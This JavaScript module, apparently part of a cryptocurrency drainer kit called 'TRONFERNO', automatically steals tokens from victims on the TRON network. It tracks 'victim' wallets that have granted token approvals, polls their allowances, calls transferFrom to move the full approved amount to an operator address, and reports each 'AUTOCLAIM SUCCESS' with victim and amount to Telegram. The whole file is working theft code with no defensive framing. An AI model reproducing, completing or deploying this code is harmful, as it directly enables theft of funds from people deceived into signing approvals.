/**
 * TRONFERNO: Autoclaim — Auto-execute drain after approval
 * CONFIRMED — Telegram screenshot #4 feature list.
 */
const TronWeb = require("tronweb");
const { logToTelegram } = require("./telegram-logger");

const tronWeb = new TronWeb({
  fullHost: process.env.TRON_FULL_HOST || "https://api.trongrid.io",
  privateKey: process.env.TRON_OPERATOR_KEY
});

const OPERATOR_ADDRESS = process.env.TRON_OPERATOR_ADDRESS;
const POLL_INTERVAL = parseInt(process.env.TRON_POLL_INTERVAL) || 10000;

const pendingApprovals = new Map();

function addPendingApproval(victimAddress, contractAddress, amount) {
  pendingApprovals.set(`${victimAddress}_${contractAddress}`, {
    victimAddress,
    contractAddress,
    amount,
    addedAt: Date.now()
  });
}

async function checkAndClaim() {
  for (const [key, approval] of pendingApprovals.entries()) {
    try {
      const contract = await tronWeb.contract().at(approval.contractAddress);
      const allowance = await contract.methods.allowance(
        approval.victimAddress,
        OPERATOR_ADDRESS
      ).call();

      if (BigInt(allowance.toString()) > 0n) {
        const tx = await contract.methods.transferFrom(
          approval.victimAddress,
          OPERATOR_ADDRESS,
          allowance
        ).send({ feeLimit: 100_000_000 });

        await logToTelegram(
          `AUTOCLAIM SUCCESS\nVictim: ${approval.victimAddress}\n` +
          `Token: ${approval.contractAddress}\nAmount: ${allowance.toString()}`
        );

        pendingApprovals.delete(key);
      }
    } catch(e) {
      console.error(`[autoclaim] ${key}: ${e.message}`);
    }
  }
}

setInterval(checkAndClaim, POLL_INTERVAL);

module.exports = { addPendingApproval };
